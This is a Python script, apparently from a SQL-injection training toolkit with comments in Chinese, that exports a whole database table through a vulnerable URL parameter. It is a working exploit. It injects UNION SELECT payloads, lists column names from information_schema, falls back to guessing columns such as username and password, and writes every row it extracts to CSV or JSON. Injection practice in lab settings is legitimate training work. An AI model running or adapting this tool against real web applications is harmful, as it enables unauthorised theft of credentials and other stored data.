#!/usr/bin/env python3
# -*- coding: utf-8 -*-
import os, sys
sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))
from sqli_common import *
"""
数据导出 —— 把整张表拉成 CSV / JSON
------------------------------------------------------------------
一行一起取：把每列用分隔符拼起来，一次 UNION 拿一行。
分隔符要选数据里不会出现的字符，否则会切错（用 0x7c 竖线最稳，一般业务数据不含）。
"""
import argparse, csv, io, json, urllib.parse

def build(url, key, orig, payload, comment, quote):
    u = urllib.parse.urlparse(url)
    qs = urllib.parse.parse_qs(u.query, keep_blank_values=True)
    qs[key] = [(orig or "1") + quote + payload + comment]
    return u._replace(query=urllib.parse.urlencode(qs, doseq=True)).geturl()

def main():
    ap = argparse.ArgumentParser(
        description="数据导出：按行把表数据拉回来，存成 CSV 或 JSON。",
        epilog="例：python 07_dump/data_export.py --url \"http://lab/vuln/get?id=1\" --param id --cols 3 --quote \"\" --table users")
    ap.add_argument("--url", required=True, help="目标 URL（带参数）")
    ap.add_argument("--param", help="注入参数名")
    ap.add_argument("--cols", type=int, default=3, help="页面列数，默认 3")
    ap.add_argument("--pos", type=int, default=1, help="回显列序号")
    ap.add_argument("--table", default="users", help="要导出的表名，默认 users")
    ap.add_argument("--columns", help="逗号分隔的列名，例如 id,username,flag。不写就先用 schema_dump 查")
    ap.add_argument("--limit", type=int, default=50, help="最多导多少行，默认 50")
    ap.add_argument("--out", help="另存为 CSV 的路径；不写就只打印")
    ap.add_argument("--quote", default="'", help="闭合引号，数字型传空字符串")
    ap.add_argument("--comment", default="-- -", help="注释符")
    ap.add_argument("--base", help="参数原始值")
    ap.add_argument("--header", action="append", help="附加请求头")
    ap.add_argument("--cookie", help="Cookie")
    ap.add_argument("--timeout", type=float, default=10, help="超时秒数")
    ap.add_argument("--json", action="store_true", help="输出 JSON")
    a = ap.parse_args()

    cols = [c.strip() for c in (a.columns or "").split(",") if c.strip()]

    hd = {}
    for h in (a.header or []):
        if ":" in h:
            k, v = h.split(":", 1)
            hd[k.strip()] = v.strip()
    if a.cookie:
        hd["Cookie"] = a.cookie

    u = urllib.parse.urlparse(a.url)
    qs = urllib.parse.parse_qs(u.query, keep_blank_values=True)
    key = a.param or (list(qs)[0] if qs else None)
    if not key:
        die("URL 没有参数，用 --param 指定")
    orig = a.base or (qs.get(key, ["1"])[0] if qs.get(key) else "1")


    def run(expr_):
        for w in ("concat(0x7e,%s,0x7e)" % expr_, "('~'||%s||'~')" % expr_):
            page = ["NULL"] * a.cols
            page[a.pos - 1] = w
            r = http(build(a.url, key, orig, " UNION SELECT " + ",".join(page), a.comment, a.quote),
                     headers=hd, timeout=a.timeout)
            if guess_dbms(r.text):
                continue
            t = r.text or ""
            i, j = t.find("~"), t.find("~", t.find("~") + 1)
            if i >= 0 and j > i:
                return t[i + 1:j]
        return None

    # 没给 --columns 就自动摸字段清单（摸不到按常见列兜底）
    if not cols:
        got = run("(SELECT group_concat(column_name) FROM information_schema.columns"
                  " WHERE table_name='%s')" % a.table)
        if got:
            cols = [c.strip() for c in got.split(",") if c.strip()]
            ok("自动取到字段：%s" % ", ".join(cols))
        else:
            cols = ["id", "username", "password", "flag"]
            warn("没摸到字段清单，先按常见列试：%s" % ", ".join(cols))

    SEP = "|"
    # 每行拼成 "值1|值2|值3"，外面再包一对 ~ 方便定位
    inner = ("||'" + SEP + "'||").join("ifnull(%s,'')" % c for c in cols)
    expr = "(SELECT group_concat(%s) FROM %s)" % ("%s" % inner, a.table)
    expr_sqlite = "(SELECT group_concat(%s,'~') FROM %s)" % (inner, a.table)

    info("导出 %s(%s) ……" % (a.table, ",".join(cols)))
    raw = run(expr_sqlite) or run(expr)
    if not raw:
        bad("取不到数据。三点：①表名/字段名对吗 ②列数对吗 ③group_concat 长度可能被截断（改 --limit 或分页）")
        sys.exit(1)

    rows = [r.split(SEP) for r in raw.split("~") if r]
    rows = rows[:a.limit]

    if a.out:
        with open(a.out, "w", encoding="utf-8-sig", newline="") as f:
            w = csv.writer(f)
            w.writerow(cols)
            w.writerows(rows)
        ok("已写 %s（%d 行）" % (a.out, len(rows)))
    if a.json:
        json_out({"table": a.table, "columns": cols,
                  "rows": [dict(zip(cols, r)) for r in rows]})
        return
    print()
    table(rows, cols)
    print()
    ok("共 %d 行" % len(rows))

if __name__ == "__main__":
    main()
